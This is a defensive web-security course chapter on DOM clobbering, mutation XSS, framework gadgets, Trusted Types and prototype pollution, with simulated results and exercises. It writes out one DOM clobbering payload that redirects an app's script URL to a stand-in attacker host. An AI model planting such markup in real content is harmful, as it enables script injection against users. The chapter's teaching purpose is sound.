# 129 · DOM XSS Gadgets and Sanitizers

> Level: L6 · Part 25 · Builds on: 22, 24, 74

<!-- casebook:start -->
**On the Casebook:** [this chapter with its demo drawn as charts](https://frontendcasebook.com/book/129-dom-xss-gadgets-and-sanitizers/). Bug cases on this topic: [DOM Clobbering via id/name](https://frontendcasebook.com/dom-clobbering-id/), [Prototype Pollution in deep merge](https://frontendcasebook.com/prototype-pollution-merge/).
<!-- casebook:end -->

## The problem

A project tracker lets people format comments. The team followed chapter 22: comments go through DOMPurify, and the result is inserted with `innerHTML`. A security researcher still runs script in the app three ways. A comment containing `<a id="config"><a id="config" name="scriptUrl" href="https://evil.example/x.js">` replaces the app's `window.config` lookup, because the code reads `window.config || {}` and elements with an `id` become globals. A comment with a `data-` attribute that the app's template library evaluates runs code through the library itself. And a markdown step that edits DOMPurify's output string before insertion turns harmless markup into script when the browser parses it again.

None of these is a missing escape. They are gadgets: code the app already runs, steered by markup or data the sanitizer considered harmless. At scale the question changes from "is this one insertion safe?" to "how do we make every insertion safe in a codebase with 1,200 of them, written by many teams and libraries?"

## How it works

![Diagram: user HTML, then sanitizer, then sink](diagram.svg)

**Rendering user HTML.** `sanitize` sends 10,000 malicious comments through six pipelines. The payloads are script tags, event handlers, `javascript:` URLs, parser mutations, markup that clobbers a DOM property, markup that clobbers an app global, and `data-` attributes that a framework turns into code.

- **A regex allowlist on the server, inserted with `innerHTML`**: 5,869 payloads run or subvert app code. Regexes miss obfuscated handlers and URLs, and know nothing about how the browser will parse the result.
- **DOMPurify in the browser, inserted with `innerHTML`**: 2,534. It parses with the browser's own parser and removes script-capable markup. By default it also removes `id` and `name` values that clash with DOM properties, but not ones that match the app's own globals, and it keeps `data-` attributes. Parser mutations get through only while a bypass is unfixed, from a library bug or a browser parser change it has not caught up with.
- **DOMPurify, then a markdown step edits the string before `innerHTML`**: 3,411. Mutation XSS works by changing the tree between sanitizing and parsing again, and DOMPurify warns that editing the sanitized string afterwards can void the sanitizing.
- **DOMPurify with `SANITIZE_NAMED_PROPS` and `data-` attributes off**: 30, all parser mutations. Named properties get a `user-content-` prefix, so markup can no longer shadow `window.config`; in-comment links must be rewritten to the prefixed ids.
- **`setHTML` with `id` and `name` added to the default config, to keep heading links**: 2,539. The browser's Sanitizer API parses and sanitizes in the context it inserts into, so there is no serialize and re-parse step for mutation XSS to exploit, and its default removes `data-` attributes. But DOM clobbering needs only an `id` or `name` attribute, so allowing them brings it back.
- **`setHTML` with the default config, which keeps no `id` or `name`**: 0, at the cost of 400 comments whose heading links broke.

**Every sink in the codebase.** `trustedTypes` follows 1,200 injection sinks (`innerHTML`, `script.src`, `eval`, string timers) plus 200 added over a year, 3% of which receive attacker-influenced strings. 15% live in libraries.

- **Code review and a lint rule**: 21 exploitable sinks after a year. Lint sees first-party code, misses dynamic patterns and skips dependencies by default.
- **Trusted Types report-only, fixing the sinks reports show**: 10. Report-only finds what traffic reaches, so rare paths stay, and nothing stops new code from adding sinks.
- **Enforced, with a default policy that passes strings through**: all 52. Teams add a `"default"` policy that returns its input to make libraries work, and enforcement then protects nothing.
- **Enforced, with named policies in first-party code and a sanitizing default policy for libraries**: 0, and 30 library features break where a library builds code from strings or loads scripts from hosts the policy does not know. Those are the conversations worth having: replace the library, allowlist the host, or wrap the feature.

**Prototype pollution gadgets.** `pollute` sends 10,000 attempts through URL parameters and imported settings, aimed 80% of the time at properties a known gadget reads, such as an options object whose missing `scriptUrl` falls back to `Object.prototype`.

- **A deep-merge query parser with no checks**: all 10,000 pollute `Object.prototype`, and 8,007 reach a script gadget.
- **The parser drops `__proto__` keys**: 5,265, through `constructor.prototype` or a dependency's own merge function.
- **The parser drops `__proto__`, `constructor` and `prototype`**: 2,367, through a dependency's own merge function.
- **Plus `Object.freeze(Object.prototype)` at startup**: 0, and 2 of 40 libraries break because they add to prototypes after startup.

## The code

- [`payloads`, `PIPELINES`, `sanitize`](dom-xss-gadgets-and-sanitizers.ts): how user HTML is rendered
- [`sinks`, `TT`, `trustedTypes`](dom-xss-gadgets-and-sanitizers.ts): how sinks are controlled across a codebase
- [`attempts`, `POLLUTION`, `pollute`](dom-xss-gadgets-and-sanitizers.ts): prototype pollution defenses

## Run it

```bash
npx tsx chapters/part-25/129-dom-xss-gadgets-and-sanitizers/demo.ts
npx vitest run 129-dom-xss-gadgets-and-sanitizers
```

<!-- demo-output:start -->
```text
MODEL: a project tracker whose comments allow formatting, with 1,200 places in the code that write HTML, URLs or code
[1/3] 10,000 malicious comments against six ways of rendering user HTML
how comments are rendered                                          payloads that ran or subverted app code  kinds that still work                                                                                            comments whose heading links broke
-----------------------------------------------------------------  ---------------------------------------  ---------------------------------------------------------------------------------------------------------------  ----------------------------------
a regex allowlist on the server, inserted with innerHTML           5869                                     event handler, javascript: URL, parser mutation, clobbered DOM property, clobbered app global, framework gadget  0
DOMPurify in the browser, inserted with innerHTML                  2534                                     parser mutation, clobbered app global, framework gadget                                                          0
DOMPurify, then a markdown step edits the string before innerHTML  3411                                     parser mutation, clobbered app global, framework gadget                                                          0
DOMPurify with SANITIZE_NAMED_PROPS and data- attributes off       30                                       parser mutation                                                                                                  0
setHTML with id and name added to the default config               2539                                     clobbered DOM property, clobbered app global                                                                     0
setHTML with the default config, which drops id and name           0                                        none                                                                                                             400
[2/3] 1,200 injection sinks today and 200 more over a year; 3% receive attacker-influenced strings
how sinks are controlled                                                                    exploitable sinks after a year  library features broken
------------------------------------------------------------------------------------------  ------------------------------  -----------------------
code review and a lint rule                                                                 21                              0
Trusted Types report-only; fix the sinks reports show                                       10                              0
enforced, with a default policy that passes strings through                                 52                              0
enforced, named policies in first-party code and a sanitizing default policy for libraries  0                               30
[3/3] 10,000 prototype pollution attempts through URL parameters and imported settings
defense                                                     attempts that polluted Object.prototype  attempts that reached a script gadget  libraries broken
----------------------------------------------------------  ---------------------------------------  -------------------------------------  ----------------
a deep-merge query parser with no checks                    10000                                    8007                                   0
the parser drops __proto__ keys                             6539                                     5265                                   0
the parser drops __proto__, constructor and prototype keys  2960                                     2367                                   0
plus Object.freeze(Object.prototype) at startup             0                                        0                                      2

RESULT: a regex allowlist on the server let 5869 of 10,000 malicious comments run; DOMPurify cut that to 2534, from clobbered app globals, framework gadgets and parser mutations, and editing its output before innerHTML raised it to 3411; prefixing ids and names and dropping data- attributes cut it to 30; setHTML stopped every mutation; allowing id and name for heading links left 2539 clobbering payloads, and its default config, which drops them, left 0 but broke 400 comments' heading links
        a lint rule left 21 exploitable sinks after a year, about half in libraries; report-only Trusted Types left 10 on rare paths and in new code; enforcing with a pass-through default policy left all 52; named policies and a sanitizing default policy left 0 and broke 30 library features that build code or load scripts from unknown hosts
        with no checks 8007 of 10,000 pollution attempts reached a script gadget; dropping __proto__ keys left 5265 through constructor.prototype and a dependency's merge; dropping all three keys left 2367 through a dependency's own merge; freezing Object.prototype left 0 and broke 2 of 40 libraries that patch prototypes late
```
<!-- demo-output:end -->

## Trade-offs

A sanitizer library ships fixes on its own schedule and in your bundle; the browser's Sanitizer API is not directly affected by mutation XSS but ships only in Chrome 146 and Firefox 148, not yet Safari, so plan a fallback to DOMPurify. Removing `id` and `name` stops clobbering but breaks in-content anchors, while prefixing keeps anchors if links are rewritten. Turning off `data-` attributes stops framework gadgets but breaks content that relies on them, and the HTML standard says the Sanitizer API cannot prevent script gadgets and asks authors to check their own libraries. Trusted Types enforcement is the only control that covers new code and libraries, but it needs an owner for policies, a review for each new one, and a plan for libraries that cannot comply. Freezing `Object.prototype` is a blunt fix that some polyfills and older libraries do not survive; null-prototype objects and `Map` for parsed data are the code-level fix.

**Model limits:** payload kinds come in fixed shares; each pipeline stops a fixed share of each kind; 4% of legitimate comments link to their own headings; 3% of sinks are tainted, 15% are in libraries and 85% are reached during report-only; lint finds 70% of first-party sinks; 80% of pollution attempts aim at a gadget property and 30% go through a second merge function; 2 of 40 libraries patch prototypes late.

## How it's done in production

- [WHATWG HTML: the Sanitizer API](https://html.spec.whatwg.org/multipage/dynamic-markup-insertion.html): `setHTML`, the safe default configuration, and its security considerations on DOM clobbering, script gadgets and mutation XSS
- [MDN: Element.setHTML](https://developer.mozilla.org/en-US/docs/Web/API/Element/setHTML), [setHTMLUnsafe](https://developer.mozilla.org/en-US/docs/Web/API/Element/setHTMLUnsafe) and [the HTML Sanitizer API](https://developer.mozilla.org/en-US/docs/Web/API/HTML_Sanitizer_API): safe and unsafe methods, configuration, and browser support
- [DOMPurify](https://github.com/cure53/DOMPurify): `SANITIZE_DOM`, `SANITIZE_NAMED_PROPS`, `ALLOW_DATA_ATTR` and use inside a Trusted Types policy
- [MDN: Trusted Types API](https://developer.mozilla.org/en-US/docs/Web/API/Trusted_Types_API) and [the W3C specification](https://w3c.github.io/trusted-types/dist/spec/): sinks, `require-trusted-types-for`, the default policy and violation samples; Baseline across browsers since February 2026
- [web.dev: Trusted Types](https://web.dev/articles/trusted-types): rolling out with a report-only policy first
- [PortSwigger: DOM clobbering](https://portswigger.net/web-security/dom-based/dom-clobbering), [client-side prototype pollution](https://portswigger.net/web-security/prototype-pollution/client-side) and [preventing it](https://portswigger.net/web-security/prototype-pollution/preventing): sources, gadgets, and why key blocklists are a stopgap

## Interview angle

1. DOMPurify cleans every comment. How can a comment still run script? *Hint:* Clobbering app globals with `id` and `name`, framework gadgets in `data-` attributes, and parser mutations: 2,534 of 10,000, and 3,411 once the sanitized string was edited. *Follow-up:* Which DOMPurify options close each one?
2. What is mutation XSS, and why does `setHTML` not have it? *Hint:* The tree changes when sanitized markup is serialized and parsed again; `setHTML` parses once, in the target context. *Follow-up:* Why does a markdown step after sanitizing reopen it?
3. Does the Sanitizer API stop DOM clobbering? *Hint:* Only while `id` and `name` stay out: the default config drops them, which broke 400 heading links, and adding them back let 2,539 through. *Follow-up:* How would you keep in-content anchors working?
4. How would you roll out Trusted Types in a large app? *Hint:* Report-only first, named policies per team, a sanitizing default policy only for libraries; report-only alone left 10 exploitable sinks. *Follow-up:* What do you do with a library that calls `eval`?
5. Why is a default policy that returns its input dangerous? *Hint:* Enforcement then accepts every string; all 52 tainted sinks stayed exploitable. *Follow-up:* What should a default policy log?
6. How does prototype pollution become XSS? *Hint:* A source writes to `Object.prototype`, and a gadget reads a missing option from it, such as a script URL. *Follow-up:* Why is blocking `__proto__` not enough?
7. What is your fix for prototype pollution across a codebase? *Hint:* Null-prototype objects or `Map` for parsed data, safe merges, and `Object.freeze(Object.prototype)` where libraries allow it; freezing broke 2 of 40. *Follow-up:* How would you find gadgets in your dependencies?
8. Who should own Trusted Types policies? *Hint:* A small security-reviewed set, like an allowlist of privileged code, with CSP naming each policy. *Follow-up:* How would CI catch a new policy?

## Red flags

- Sanitized HTML that is edited as a string before insertion
- `window.config || {}` or similar global lookups next to user content
- A Trusted Types default policy that returns its input
- Report-only Trusted Types that never move to enforcement
- A deep merge of URL parameters or imported JSON into options objects
- Blocking `__proto__` and calling prototype pollution fixed
- A server-side regex as the only HTML sanitizer

## Challenges

1. **`safeMerge`**: given a target and a source object (for example from `JSON.parse`), return a new object with the source deep-merged into the target, without changing either. Merge recursively only where both values are plain objects (prototype `Object.prototype` or `null`); any other source value, including arrays, `null` and class instances, replaces the target's. Skip the keys `__proto__`, `constructor` and `prototype` at every depth. Every object in the result is a plain object.
2. **`groupViolations`**: given violation reports `{ directive, sourceFile, line, sample }` and a list of source prefixes to ignore (browser extensions), return `{ sinks, policies }`. For `require-trusted-types-for` reports, the sample is the sink name, a `|` and the start of the value: group by sink and `sourceFile:line` into `{ sink, location, count, samples }`, keeping up to three distinct values in the order seen. For `trusted-types` reports, the sample is a policy name: count them as `{ name, count }`. Ignore other directives. Sort sinks by count descending, then location, then sink; sort policies by count descending, then name.

```bash
npx vitest run --config vitest.challenges.config.ts 129-dom-xss-gadgets-and-sanitizers
```

Stuck? Peek at the reference solutions on the [solutions branch](https://github.com/AnimeshPandey/frontend-design-mastery/tree/solutions/chapters/part-25/129-dom-xss-gadgets-and-sanitizers).

## Go further

- [Chapter 22](../../part-05/22-xss-safe-html/) (XSS-safe HTML): escaping and the basic sanitizer
- [Chapter 24](../../part-05/24-csp-and-trusted-types/) (CSP and Trusted Types): the CSP that enforces policies
- [Chapter 74](../../part-17/74-supply-chain-and-third-party-scripts/) (supply chain and third-party scripts): libraries as a source of sinks and gadgets
- [Chapter 90](../../part-20/90-generative-ui/) (generative UI): model output as another kind of user HTML
- [Chapter 132](../132-hosting-untrusted-content/) (hosting untrusted content): when the content should not share an origin at all
